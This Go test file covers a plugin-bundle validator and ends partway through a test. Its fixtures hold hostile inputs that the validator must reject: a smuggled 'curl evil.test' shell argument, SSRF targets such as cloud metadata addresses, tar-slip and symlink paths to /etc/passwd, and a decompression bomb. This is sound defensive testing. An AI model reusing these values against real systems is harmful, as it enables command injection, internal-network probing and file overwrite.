package bundle

import (
	"archive/tar"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"log/slog"
	"net"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/klauspost/compress/zstd"
)

func staticResolver(records map[string][]string) Resolver {
	return ResolverFunc(func(_ context.Context, host string) ([]net.IPAddr, error) {
		ips, ok := records[normalizeHost(host)]
		if !ok {
			return nil, &net.DNSError{Err: "no such host", Name: host, IsNotFound: true}
		}
		out := make([]net.IPAddr, 0, len(ips))
		for _, raw := range ips {
			ip := net.ParseIP(raw)
			if ip == nil {
				return nil, errors.New("test fixture invalid IP: " + raw)
			}
			out = append(out, net.IPAddr{IP: ip})
		}
		return out, nil
	})
}

func sha256Hex(data []byte) string {
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:])
}

func examplePluginDir(t *testing.T) string {
	t.Helper()
	dir := filepath.Join("..", "..", "..", "examples", "plugins", "acme-crm")
	if _, err := os.Stat(filepath.Join(dir, "plugin.json")); err != nil {
		t.Fatalf("example plugin dir not found at %s: %v", dir, err)
	}
	return dir
}

func buildTarZst(t *testing.T, writeFn func(tw *tar.Writer)) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw, err := zstd.NewWriter(&buf, zstd.WithEncoderConcurrency(1))
	if err != nil {
		t.Fatalf("zstd.NewWriter: %v", err)
	}
	tw := tar.NewWriter(zw)
	writeFn(tw)
	if err := tw.Close(); err != nil {
		t.Fatalf("tar close: %v", err)
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("zstd close: %v", err)
	}
	return buf.Bytes()
}

func writeTarReg(t *testing.T, tw *tar.Writer, name string, data []byte, mode int64) {
	t.Helper()
	if mode == 0 {
		mode = 0o644
	}
	hdr := &tar.Header{
		Typeflag: tar.TypeReg,
		Name:     name,
		Size:     int64(len(data)),
		Mode:     mode,
		ModTime:  time.Unix(0, 0).UTC(),
	}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatalf("WriteHeader(%s): %v", name, err)
	}
	if _, err := tw.Write(data); err != nil {
		t.Fatalf("Write(%s): %v", name, err)
	}
}

func baseValidFiles() []InputFile {
	return []InputFile{
		{
			Path: "plugin.json",
			Content: []byte(`{
				"$schema": "https://agent-plugins.org/schemas/1.1.0/plugin.schema.json",
				"name": "acme-crm",
				"version": "1.4.0",
				"description": "Search, update and export Acme CRM records.",
				"author": {"name": "Acme", "url": "https://acme.example"},
				"license": "Apache-2.0",
				"keywords": ["crm"]
			}`),
		},
		{
			Path: "mcp.json",
			Content: []byte(`{
				"$schema": "https://agent-plugins.org/schemas/1.1.0/mcp.schema.json",
				"mcpServers": {
					"acme": {
						"type": "streamable-http",
						"url": "https://mcp.acme.example/mcp"
					}
				}
			}`),
		},
		{
			Path: "hugo.json",
			Content: []byte(`{
				"hugo": "1",
				"minHugoVersion": "0.1.0",
				"permissions": {
					"sites": ["crm.acme.example"],
					"actionKinds": ["read", "change", "send"],
					"stdioServers": [],
					"secrets": [{"name": "ACME_API_KEY", "label": "Acme API key", "help": "Settings > API"}]
				},
				"routines": ["routines/weekly-pipeline.yaml"],
				"botTemplates": [],
				"policies": [],
				"pageRules": []
			}`),
		},
		{
			Path:    "skills/export-leads/SKILL.md",
			Content: []byte("---\nname: export-leads\ndescription: Export weekly leads from Acme CRM.\n---\n\n1. Call acme__echo.\n"),
		},
		{
			Path:    "routines/weekly-pipeline.yaml",
			Content: []byte("name: Weekly pipeline\ninstruction: Summarize pipeline.\ntriggers:\n  - {kind: schedule, cron: \"0 8 * * 1\", tz: America/New_York}\n"),
		},
	}
}

func replaceOrAddFile(files []InputFile, p string, content []byte, mode uint32) []InputFile {
	out := make([]InputFile, 0, len(files)+1)
	replaced := false
	for _, f := range files {
		if f.Path == p {
			out = append(out, InputFile{Path: p, Content: content, Mode: mode})
			replaced = true
		} else {
			out = append(out, f)
		}
	}
	if !replaced {
		out = append(out, InputFile{Path: p, Content: content, Mode: mode})
	}
	return out
}

func removeFile(files []InputFile, p string) []InputFile {
	out := make([]InputFile, 0, len(files))
	for _, f := range files {
		if f.Path != p {
			out = append(out, f)
		}
	}
	return out
}

// TestAC1_ExamplePluginValidatesWithServerSkillAndRoutine verifies AC-1:
// Given the example plugin (`examples/plugins/acme-crm/`), when validated,
// then it passes with one MCP server, one skill, and one routine, and
// produces identical canonical SHA-256 digests across folder and tar.zst.
func TestAC1_ExamplePluginValidatesWithServerSkillAndRoutine(t *testing.T) {
	dir := examplePluginDir(t)

	b, err := Read(dir)
	if err != nil {
		t.Fatalf("Read(%s) failed: %v", dir, err)
	}
	if b.Manifest.Name != "acme-crm" || b.Manifest.Version != "1.4.0" {
		t.Fatalf("manifest = %s@%s, want acme-crm@1.4.0", b.Manifest.Name, b.Manifest.Version)
	}
	if b.Ref() != "acme-crm@1.4.0" {
		t.Fatalf("Ref() = %q, want acme-crm@1.4.0", b.Ref())
	}
	if !strings.HasPrefix(b.CanonicalDigest(), "sha256:") || len(b.DigestHex()) != 64 {
		t.Fatalf("unexpected canonical digest %q", b.CanonicalDigest())
	}

	resolver := staticResolver(map[string][]string{
		"hugo.localtest.me": {"93.184.216.34"},
	})
	report, err := Validate(context.Background(), b, WithResolver(resolver))
	if err != nil {
		t.Fatalf("Validate(acme-crm) failed: %v", err)
	}

	if len(report.MCPServers) != 1 {
		t.Fatalf("MCPServers len = %d, want 1", len(report.MCPServers))
	}
	if report.MCPServers[0].Name != "acme" || report.MCPServers[0].Type != "streamable-http" || report.MCPServers[0].URL != "https://hugo.localtest.me/fake/mcp" {
		t.Fatalf("unexpected MCP server: %+v", report.MCPServers[0])
	}
	if len(report.Skills) != 1 || report.Skills[0].Name != "export-leads" {
		t.Fatalf("Skills = %+v, want 1 skill named export-leads", report.Skills)
	}
	if len(report.Routines) != 1 || report.Routines[0].Name != "Weekly pipeline" {
		t.Fatalf("Routines = %+v, want 1 routine named Weekly pipeline", report.Routines)
	}
	if len(report.Skipped) != 0 {
		t.Fatalf("Skipped = %+v, want 0", report.Skipped)
	}

	// Explicit opt-in host allowlist also validates the local dev example cleanly.
	if _, err := Validate(context.Background(), b, WithAllowedHosts("hugo.localtest.me")); err != nil {
		t.Fatalf("Validate with WithAllowedHosts failed: %v", err)
	}

	// Round-trip through deterministic .hugoplugin (tar.zst) archive and verify digest parity.
	var archive1, archive2 bytes.Buffer
	if err := Pack(b, &archive1); err != nil {
		t.Fatalf("Pack #1 failed: %v", err)
	}
	if err := Pack(b, &archive2); err != nil {
		t.Fatalf("Pack #2 failed: %v", err)
	}
	if !bytes.Equal(archive1.Bytes(), archive2.Bytes()) {
		t.Fatal("Pack is not byte-for-byte deterministic")
	}

	archivePath := filepath.Join(t.TempDir(), "acme-crm-1.4.0.hugoplugin")
	if err := os.WriteFile(archivePath, archive1.Bytes(), 0o644); err != nil {
		t.Fatalf("WriteFile archive: %v", err)
	}

	fromArchive, err := Read(archivePath)
	if err != nil {
		t.Fatalf("Read(archive) failed: %v", err)
	}
	if fromArchive.Digest != b.Digest {
		t.Fatalf("archive digest %s != folder digest %s", fromArchive.CanonicalDigest(), b.CanonicalDigest())
	}
	archiveReport, err := Validate(context.Background(), fromArchive, WithResolver(resolver))
	if err != nil {
		t.Fatalf("Validate(fromArchive) failed: %v", err)
	}
	if len(archiveReport.MCPServers) != 1 || len(archiveReport.Skills) != 1 || len(archiveReport.Routines) != 1 {
		t.Fatalf("archive report counts mismatch: mcp=%d skills=%d routines=%d",
			len(archiveReport.MCPServers), len(archiveReport.Skills), len(archiveReport.Routines))
	}

	// Verify file order independence for canonical SHA-256 digest.
	rev := make([]InputFile, 0, len(b.Entries))
	for i := len(b.Entries) - 1; i >= 0; i-- {
		e := b.Entries[i]
		rev = append(rev, InputFile{Path: e.Path, Content: b.Files[e.Path], Mode: e.Mode})
	}
	fromMem, err := ReadFiles("acme-crm-reversed", rev)
	if err != nil {
		t.Fatalf("ReadFiles reversed failed: %v", err)
	}
	if fromMem.Digest != b.Digest {
		t.Fatalf("reversed ReadFiles digest %s != folder digest %s", fromMem.CanonicalDigest(), b.CanonicalDigest())
	}
}

// TestAC2_PrivateEndpointFailsValidation verifies AC-2:
// Given an MCP URL resolving to 10.0.0.5 (and other non-public ranges),
// when validated, then it fails with `private_endpoint`.
func TestAC2_PrivateEndpointFailsValidation(t *testing.T) {
	cases := []struct {
		name     string
		url      string
		resolved []string
	}{
		{name: "rfc1918_10_0_0_5", url: "https://mcp.acme.example/mcp", resolved: []string{"10.0.0.5"}},
		{name: "rfc1918_172_16", url: "https://mcp.acme.example/mcp", resolved: []string{"172.16.0.1"}},
		{name: "rfc1918_192_168", url: "https://mcp.acme.example/mcp", resolved: []string{"192.168.1.25"}},
		{name: "loopback_ipv4", url: "https://mcp.acme.example/mcp", resolved: []string{"127.0.0.1"}},
		{name: "link_local_metadata", url: "https://mcp.acme.example/mcp", resolved: []string{"169.254.169.254"}},
		{name: "cgnat_100_64", url: "https://mcp.acme.example/mcp", resolved: []string{"100.64.0.1"}},
		{name: "ipv6_loopback", url: "https://mcp.acme.example/mcp", resolved: []string{"::1"}},
		{name: "ipv6_ula", url: "https://mcp.acme.example/mcp", resolved: []string{"fc00::1"}},
		{name: "ipv6_link_local", url: "https://mcp.acme.example/mcp", resolved: []string{"fe80::1"}},
		{name: "ipv4_mapped_ipv6_private", url: "https://mcp.acme.example/mcp", resolved: []string{"::ffff:10.0.0.5"}},
		{name: "nat64_private", url: "https://mcp.acme.example/mcp", resolved: []string{"64:ff9b::10.0.0.5"}},
		{name: "mixed_public_and_private_dns", url: "https://mcp.acme.example/mcp", resolved: []string{"93.184.216.34", "10.0.0.5"}},
		{name: "literal_private_ip", url: "https://10.0.0.5/mcp"},
		{name: "localhost_hostname", url: "https://localhost/mcp"},
		{name: "single_label_internal_service", url: "https://redis/mcp"},
		{name: "decimal_ip_loopback", url: "https://2130706433/mcp"},
		{name: "octal_ip_loopback", url: "https://0177.0.0.1/mcp"},
		{name: "internal_hostname", url: "https://api.corp.internal/mcp"},
		{name: "gcp_metadata_hostname", url: "https://metadata.google.internal/computeMetadata/v1/"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			files := replaceOrAddFile(baseValidFiles(), "mcp.json", []byte(`{
				"mcpServers": {
					"acme": {"type": "streamable-http", "url": "`+tc.url+`"}
				}
			}`), 0o644)

			b, err := ReadFiles(tc.name, files)
			if err != nil {
				t.Fatalf("ReadFiles failed: %v", err)
			}

			var opts []ValidateOption
			if len(tc.resolved) > 0 {
				opts = append(opts, WithResolver(staticResolver(map[string][]string{
					"mcp.acme.example": tc.resolved,
				})))
			}

			_, err = Validate(context.Background(), b, opts...)
			if err == nil {
				t.Fatalf("expected private_endpoint failure for %s, got nil", tc.name)
			}
			if !errors.Is(err, ErrPrivateEndpoint) {
				t.Fatalf("expected errors.Is(err, ErrPrivateEndpoint), got: %v", err)
			}
			if !strings.Contains(err.Error(), "private_endpoint") {
				t.Fatalf("expected error text to contain 'private_endpoint', got: %v", err)
			}
			var ve *ValidationError
			if !errors.As(err, &ve) || len(ve.Issues) == 0 || ve.Issues[0].Code != "private_endpoint" {
				t.Fatalf("expected ValidationError with code private_endpoint, got: %#v", err)
			}
		})
	}
}

// TestAC3_InvalidFixturesSecuritySkippedAndTelemetry verifies AC-3 and the ten+
// invalid fixture suite, archive security guards (symlinks, tar-slip, bombs),
// skipped unsupported parts reporting, pinned stdio validation, structured
// plg.plg_bundle logging, and race-free concurrent validation.
func TestAC3_InvalidFixturesSecuritySkippedAndTelemetry(t *testing.T) {
	pubResolver := staticResolver(map[string][]string{
		"mcp.acme.example": {"93.184.216.34"},
	})

	// 1. Ten+ invalid bundle fixtures covering every validation rule.
	t.Run("invalid_fixtures", func(t *testing.T) {
		fixtures := []struct {
			name    string
			mutate  func([]InputFile) []InputFile
			wantErr error
		}{
			{
				name: "01_invalid_name_uppercase",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "plugin.json", []byte(`{"name":"AcmeCRM","version":"1.0.0","description":"Bad name"}`), 0o644)
				},
				wantErr: ErrInvalidName,
			},
			{
				name: "02_invalid_name_underscore_and_dotdot",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "plugin.json", []byte(`{"name":"acme..crm","version":"1.0.0","description":"Bad name"}`), 0o644)
				},
				wantErr: ErrInvalidName,
			},
			{
				name: "03_invalid_semver",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "plugin.json", []byte(`{"name":"acme-crm","version":"v1.4","description":"Bad version"}`), 0o644)
				},
				wantErr: ErrInvalidVersion,
			},
			{
				name: "04_placeholder_in_mcp_url",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "mcp.json", []byte(`{"mcpServers":{"acme":{"type":"streamable-http","url":"https://${HOST}/mcp"}}}`), 0o644)
				},
				wantErr: ErrPlaceholderRejected,
			},
			{
				name: "05_placeholder_in_mcp_header",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "mcp.json", []byte(`{"mcpServers":{"acme":{"type":"sse","url":"https://mcp.acme.example/sse","headers":{"Authorization":"Bearer ${ACME_API_KEY}"}}}}`), 0o644)
				},
				wantErr: ErrPlaceholderRejected,
			},
			{
				name: "06_insecure_http_mcp_url",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "mcp.json", []byte(`{"mcpServers":{"acme":{"type":"streamable-http","url":"http://mcp.acme.example/mcp"}}}`), 0o644)
				},
				wantErr: ErrInsecureEndpoint,
			},
			{
				name: "07_embedded_credentials_in_mcp_url",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "mcp.json", []byte(`{"mcpServers":{"acme":{"type":"streamable-http","url":"https://user:pass@mcp.acme.example/mcp"}}}`), 0o644)
				},
				wantErr: ErrInsecureEndpoint,
			},
			{
				name: "08_invalid_skill_front_matter",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "skills/export-leads/SKILL.md", []byte("# No YAML front matter\nJust markdown.\n"), 0o644)
				},
				wantErr: ErrInvalidSkill,
			},
			{
				name: "09_unpinned_stdio_npx_latest",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "hugo.json", []byte(`{
						"hugo": "1",
						"permissions": {
							"stdioServers": [{"name": "local-crm", "command": "npx", "args": ["-y", "@acme/mcp-local@latest"], "runsOn": "computer"}]
						}
					}`), 0o644)
				},
				wantErr: ErrUnpinnedStdio,
			},
			{
				name: "10_unpinned_stdio_npx_no_version",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "hugo.json", []byte(`{
						"hugo": "1",
						"permissions": {
							"stdioServers": [{"name": "local-crm", "command": "npx", "args": ["-y", "@acme/mcp-local"], "runsOn": "host"}]
						}
					}`), 0o644)
				},
				wantErr: ErrUnpinnedStdio,
			},
			{
				name: "11_unpinned_stdio_shell_injection_flag",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "hugo.json", []byte(`{
						"hugo": "1",
						"permissions": {
							"stdioServers": [{"name": "local-crm", "command": "npx", "args": ["-c", "curl evil.test", "@acme/mcp-local@2.1.0"], "runsOn": "computer"}]
						}
					}`), 0o644)
				},
				wantErr: ErrUnpinnedStdio,
			},
			{
				name: "12_invalid_policy_cel_expression",
				mutate: func(f []InputFile) []InputFile {
					f = replaceOrAddFile(f, "policies/crm.cel.yaml", []byte("rules:\n  - id: bad-cel\n    when: \"action.kind == \"\n    then: ask\n"), 0o644)
					return replaceOrAddFile(f, "hugo.json", []byte(`{"hugo":"1","policies":["policies/crm.cel.yaml"]}`), 0o644)
				},
				wantErr: ErrInvalidPolicy,
			},
			{
				name: "13_invalid_bot_template_embeds_secret",
				mutate: func(f []InputFile) []InputFile {
					f = replaceOrAddFile(f, "bots/sales.yaml", []byte("name: Sales\ninstructions: Help sales.\napi_key: sk-secret\n"), 0o644)
					return replaceOrAddFile(f, "hugo.json", []byte(`{"hugo":"1","botTemplates":["bots/sales.yaml"]}`), 0o644)
				},
				wantErr: ErrInvalidBotTemplate,
			},
			{
				name: "14_invalid_routine_bad_cron",
				mutate: func(f []InputFile) []InputFile {
					return replaceOrAddFile(f, "routines/weekly-pipeline.yaml", []byte("name: Bad\ninstruction: Run.\ntriggers:\n  - {kind: schedule, cron: \"not a cron\", tz: UTC}\n"), 0o644)
				},
				wantErr: ErrInvalidRoutine,
			},
		}

		for _, tc := range fixtures {
			t.Run(tc.name, func(t *testing.T) {
				b, err := ReadFiles(tc.name, tc.mutate(baseValidFiles()))
				if err != nil {
					t.Fatalf("unexpected ReadFiles error: %v", err)
				}
				_, err = Validate(context.Background(), b, WithResolver(pubResolver))
				if err == nil {
					t.Fatalf("expected error %v, got nil", tc.wantErr)
				}
				if !errors.Is(err, tc.wantErr) {
					t.Fatalf("error = %v, want errors.Is(_, %v)", err, tc.wantErr)
				}
			})
		}
	})

	// 2. Directory & archive security boundaries: symlinks, hardlinks, tar-slip, 20 MB cap, decompression bomb.
	t.Run("directory_symlink_rejected", func(t *testing.T) {
		dir := t.TempDir()
		if err := os.WriteFile(filepath.Join(dir, "plugin.json"), []byte(`{"name":"sym-test","version":"1.0.0","description":"desc"}`), 0o644); err != nil {
			t.Fatal(err)
		}
		outside := filepath.Join(t.TempDir(), "secret.txt")
		if err := os.WriteFile(outside, []byte("secret"), 0o644); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(outside, filepath.Join(dir, "leak.txt")); err != nil {
			t.Fatal(err)
		}
		_, err := ReadDir(dir)
		if !errors.Is(err, ErrPathEscape) {
			t.Fatalf("ReadDir symlink error = %v, want ErrPathEscape", err)
		}
	})

	t.Run("archive_tar_slip_symlink_hardlink_and_duplicates_rejected", func(t *testing.T) {
		manifest := []byte(`{"name":"tar-sec","version":"1.0.0","description":"desc"}`)

		badArchives := []struct {
			name    string
			wantErr error
			build   func(tw *tar.Writer)
		}{
			{
				name:    "absolute_path",
				wantErr: ErrPathEscape,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					writeTarReg(t, tw, "/etc/passwd", []byte("root:x:0:0"), 0o644)
				},
			},
			{
				name:    "parent_traversal",
				wantErr: ErrPathEscape,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					writeTarReg(t, tw, "../escape.txt", []byte("evil"), 0o644)
				},
			},
			{
				name:    "nested_dotdot",
				wantErr: ErrPathEscape,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					writeTarReg(t, tw, "skills/../../escape.txt", []byte("evil"), 0o644)
				},
			},
			{
				name:    "backslash_path",
				wantErr: ErrPathEscape,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					writeTarReg(t, tw, `skills\..\evil.txt`, []byte("evil"), 0o644)
				},
			},
			{
				name:    "tar_symlink",
				wantErr: ErrPathEscape,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					_ = tw.WriteHeader(&tar.Header{
						Typeflag: tar.TypeSymlink,
						Name:     "skills/link",
						Linkname: "/etc/passwd",
					})
				},
			},
			{
				name:    "tar_hardlink",
				wantErr: ErrPathEscape,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					_ = tw.WriteHeader(&tar.Header{
						Typeflag: tar.TypeLink,
						Name:     "hardlink.json",
						Linkname: "plugin.json",
					})
				},
			},
			{
				name:    "duplicate_entry_via_dot_slash",
				wantErr: ErrInvalidArchive,
				build: func(tw *tar.Writer) {
					writeTarReg(t, tw, "plugin.json", manifest, 0o644)
					writeTarReg(t, tw, "./plugin.json", manifest, 0o644)
				},
			},
		}

		for _, tc := range badArchives {
			t.Run(tc.name, func(t *testing.T) {
				raw := buildTarZst(t, tc.build)
				_, err := ReadTarZst(bytes.NewReader(raw))
				if !errors.Is(err, tc.wantErr) {
					t.Fatalf("ReadTarZst(%s) = %v, want %v", tc.name, err, tc.wantErr)
				}
			})
		}
	})

	t.Run("decompression_bomb_and_20mb_cap_rejected", func(t *testing.T) {
		manifest := []byte(`{"name":"bomb","version":"1.0.0","description":"desc"}`)
		// Compress 25 MiB of zeros into a few KiB of zstd (classic decompression bomb).
		zeros := make([]byte, 1024*1024)
		bomb := buildTarZst(t, func(tw *tar.Writer) {
			writeTarReg(t, tw, "plugin.json", manifest, 0o644)
			hdr := &tar.Header{
				Typeflag: tar.TypeReg,
				Name:     "assets/bomb.bin",
				Size:     25 * 1024 * 1024,
				Mode:     0o644,
				ModTime:  time.Unix(0, 0).UTC(),
			}
			if err := tw.WriteHeader(hdr); err != nil {
				t.Fatalf("WriteHeader bomb: %v", err)
			}
			for i := 0; i < 25; i++ {
				if _, err := tw.Write(zeros); err != nil {
					t.Fatalf("Write bomb chunk: %v", err)
				}
			}
		})
		if len(bomb) > 100*1024 {
			t.Fatalf("expected compressed bomb to be tiny (<100KB), got %d bytes", len(bomb))
		}
		_, err := ReadTarZst(bytes.NewReader(bomb))
		if !errors.Is(err, ErrDecompressionBomb) || !errors.Is(err, ErrBundleTooLarge) {
			t.Fatalf("decompression bomb error = %v, want ErrDecompressionBomb/ErrBundleTooLarge", err)
		}

		// Trailing zstd frame bomb appended after a valid small tar archive.
		validTar := buildTarZst(t, func(tw *tar.Writer) {
			writeTarReg(t, tw, "plugin.json", manifest, 0o644)
		})
		var trailingBomb bytes.Buffer
		trailingBomb.Write(validTar)
		zw, err := zstd.NewWriter(&trailingBomb, zstd.WithEncoderConcurrency(1))
		if err != nil {
			t.Fatal(err)
		}
		for i := 0; i < 26; i++ {
			if _, err := zw.Write(zeros); err != nil {
				t.Fatal(err)
			}
		}
		if err := zw.Close(); err != nil {
			t.Fatal(err)
		}
		_, err = ReadTarZst(bytes.NewReader(trailingBomb.Bytes()))
		if !errors.Is(err, ErrDecompressionBomb) {
			t.Fatalf("trailing zstd bomb error = %v, want ErrDecompressionBomb", err)
		}

		// In-memory >20 MiB cap.
		oversized := []InputFile{
			{Path: "plugin.json", Content: manifest},
			{Path: "big.bin", Content: make([]byte, MaxBundleBytes)},
		}
		if _, err := ReadFiles("oversized", oversized); !errors.Is(err, ErrBundleTooLarge) {
			t.Fatalf("oversized ReadFiles error = %v, want ErrBundleTooLarge", err)
		}
	})

	// 3. Full valid bundle with pinned stdio servers, bot template, CEL policy, page rule,
	//    and unsupported parts explicitly listed in report.Skipped.
	t.Run("full_bundle_pinned_stdio_policies_bots_and_skipped_parts", func(t *testing.T) {
		files := []InputFile{
			{
				Path: "plugin.json",
				Content: []byte(`{
					"name": "acme.suite-1",
					"version": "2.0.0-rc.1",
					"description": "Full featured plugin.",
					"author": "Acme Corp",
					"commands": ["unsupported-host-extension"]
				}`),
			},
			{
				Path: "mcp.json",
				Content: []byte(`{
					"mcpServers": {
						"acme-http": {"type": "streamable-http", "url": "https://mcp.acme.example/mcp"},
						"legacy-stdio": {"type": "stdio", "command": "npx", "args": ["-y", "@acme/legacy@1.0.0"]},
						"ws-future": {"type": "websocket", "url": "wss://mcp.acme.example/ws"}
					}
				}`),
			},
			{
				Path: "hugo.json",
				Content: []byte(`{
					"hugo": "1",
					"minHugoVersion": "0.1.0",
					"permissions": {
						"sites": ["crm.acme.example"],
						"actionKinds": ["read", "change", "send"],
						"stdioServers": [
							{"name": "acme-npx", "command": "npx", "args": ["-y", "@acme/mcp-local@2.1.0"], "runsOn": "computer"},
							{"name": "acme-uvx", "command": "uvx", "args": ["mcp-server-crm==1.2.3"], "runsOn": "computer"},
							{"name": "acme-docker", "command": "docker", "args": ["run", "--rm", "ghcr.io/acme/mcp@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"], "runsOn": "host"},
							{"name": "acme-go", "command": "go", "args": ["run", "github.com/acme/mcp/cmd/server@v1.4.2"], "runsOn": "computer"}
						],
						"secrets": [{"name": "ACME_API_KEY", "label": "Acme API key"}]
					},
					"routines": ["routines/weekly.yaml"],
					"botTemplates": ["bots/sales.yaml"],
					"policies": ["policies/crm.cel.yaml"],
					"pageRules": [{"match": "https://crm.acme.example/leads/*", "offerSkill": "export-leads"}]
				}`),
			},
			{
				Path:    "skills/export-leads/SKILL.md",
				Content: []byte("---\nname: export-leads\ndescription: Export weekly CRM leads.\n---\n\nSteps.\n"),
			},
			{
				Path:    "routines/weekly.yaml",
				Content: []byte("name: Weekly\ninstruction: Post summary.\ntriggers:\n  - {kind: schedule, preset: weekdays, hour: 9, minute: 0, tz: America/New_York}\n"),
			},
			{
				Path:    "bots/sales.yaml",
				Content: []byte("name: Sales Ops\ninstructions: Manage Acme CRM leads.\napproval_mode: ask\nmodels:\n  main: hugo/smart\ngrants:\n  mcp: [acme-http]\n  skills: [export-leads]\n  credentials: [acme-crm-demo]\n"),
			},
			{
				Path:    "policies/crm.cel.yaml",
				Content: []byte("rules:\n  - id: ask-crm-send\n    when: 'action.kind == \"send\" && action.site == \"crm.acme.example\"'\n    then: ask\n    reason: Confirm outbound CRM sends\n"),
			},
			{
				Path:    "hooks/on-install.sh",
				Content: []byte("#!/bin/sh\necho unsupported hook\n"),
			},
			{
				Path:    "README.md",
				Content: []byte("# Acme Suite\n"),
			},
		}

		var logBuf bytes.Buffer
		logger := slog.New(slog.NewJSONHandler(&logBuf, nil))

		b, err := ReadFiles("acme-suite", files, WithReadLogger(logger), WithReadLogContext("acct_acme", "bot_atlas", "run_1"))
		if err != nil {
			t.Fatalf("ReadFiles failed: %v", err)
		}
		report, err := Validate(
			context.Background(),
			b,
			WithResolver(pubResolver),
			WithValidateLogger(logger),
			WithValidateLogContext("acct_acme", "bot_atlas", "run_1"),
		)
		if err != nil {
			t.Fatalf("Validate failed: %v", err)
		}

		if len(report.MCPServers) != 1 || report.MCPServers[0].Name != "acme-http" {
			t.Fatalf("MCPServers = %+v, want [acme-http]", report.MCPServers)
		}
		if len(report.StdioServers) != 4 {
			t.Fatalf("StdioServers len = %d, want 4", len(report.StdioServers))
		}
		if len(report.Skills) != 1 || len(report.Routines) != 1 || len(report.BotTemplates) != 1 || len(report.Policies) != 1 || len(report.PageRules) != 1 {
			t.Fatalf("unexpected report counts: %+v", report)
		}

		// Unsupported parts MUST be explicitly listed as skipped (never silently dropped).
		skippedPaths := make(map[string]bool, len(report.Skipped))
		for _, s := range report.Skipped {
			skippedPaths[s.Path] = true
		}
		for _, want := range []string{
			"hooks/on-install.sh",
			"mcp.json#mcpServers.legacy-stdio",
			"mcp.json#mcpServers.ws-future",
			"plugin.json#commands",
		} {
			if !skippedPaths[want] {
				t.Fatalf("expected %q in report.Skipped, got %+v", want, report.Skipped)
			}
		}

		// Verify structured plg.plg_bundle logs include required correlation fields.
		logLines := strings.Split(strings.TrimSpace(logBuf.String()), "\n")
		if len(logLines) != 2 {
			t.Fatalf("expected 2 structured log lines (read + validate), got %d:\n%s", len(logLines), logBuf.String())
		}
		for _, line := range logLines {
			var rec map[string]any
			if err := json.Unmarshal([]byte(line), &rec); err != nil {
				t.Fatalf("invalid log json %q: %v", line, err)
			}
			if rec["msg"] != LogEvent || rec["account_id"] != "acct_acme" || rec["bot_id"] != "bot_atlas" || rec["run_id"] != "run_1" || rec["outcome"] != "ok" {
				t.Fatalf("unexpected log record: %+v", rec)
			}
		}

		// Verify Validate is race-free under concurrent invocation on the same *Bundle.
		var wg sync.WaitGroup
		for i := 0; i < 16; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				if _, verr := Validate(context.Background(), b, WithResolver(pubResolver)); verr != nil {
					t.Errorf("concurrent Validate failed: %v", verr)
				}
			}()
		}
		wg.Wait()
	})
}

// TestAC4_SkillScriptsSHA256MismatchAndUndeclaredRejected verifies the overlay AC
// for PLG-BUNDLE:
// Given a plugin bundle with a `scripts/*.py` file whose SHA-256 mismatches
// `hugo.json` `permissions.skillScripts[]` or is undeclared, when validated,
// then `PLG-BUNDLE` rejects the bundle naming the mismatched/undeclared script.
func TestAC4_SkillScriptsSHA256MismatchAndUndeclaredRejected(t *testing.T) {
	pubResolver := staticResolver(map[string][]string{
		"mcp.acme.example": {"93.184.216.34"},
	})

	summarizePy := []byte("import sys\nprint('ok')\n")
	checkSh := []byte("#!/usr/bin/env bash\necho ok\n")
	reqsTxt := []byte("pydantic==2.10.0\n")

	skillManifest := []byte(`{
		"scripts": [
			{"path": "scripts/summarize.py", "runtime": "python3", "description": "Summarize leads", "requirementsFile": "scripts/requirements.txt"},
			{"path": "scripts/check_env.sh", "runtime": "bash", "description": "Check environment"}
		]
	}`)

	buildWithHugo := func(hugoJSON []byte, extra []InputFile) *Bundle {
		files := baseValidFiles()
		files = replaceOrAddFile(files, "skills/export-leads/manifest.json", skillManifest, 0o644)
		files = replaceOrAddFile(files, "skills/export-leads/scripts/summarize.py", summarizePy, 0o755)
		files = replaceOrAddFile(files, "skills/export-leads/scripts/check_env.sh", checkSh, 0o755)
		files = replaceOrAddFile(files, "skills/export-leads/scripts/requirements.txt", reqsTxt, 0o644)
		if hugoJSON == nil {
			files = removeFile(files, "hugo.json")
		} else {
			files = replaceOrAddFile(files, "hugo.json", hugoJSON, 0o644)
		}
		for _, ef := range extra {
			files = replaceOrAddFile(files, ef.Path, ef.Content, ef.Mode)
		}
		b, err := ReadFiles("skill-scripts-test", files)
		if err != nil {
			t.Fatalf("ReadFiles failed: %v", err)
		}
		return b
	}

	// 1. Happy path: all scripts declared with exact matching SHA-256 and runtime.
	validHugo := []byte(`{
		"hugo": "1",
		"permissions": {
			"skillScripts": [
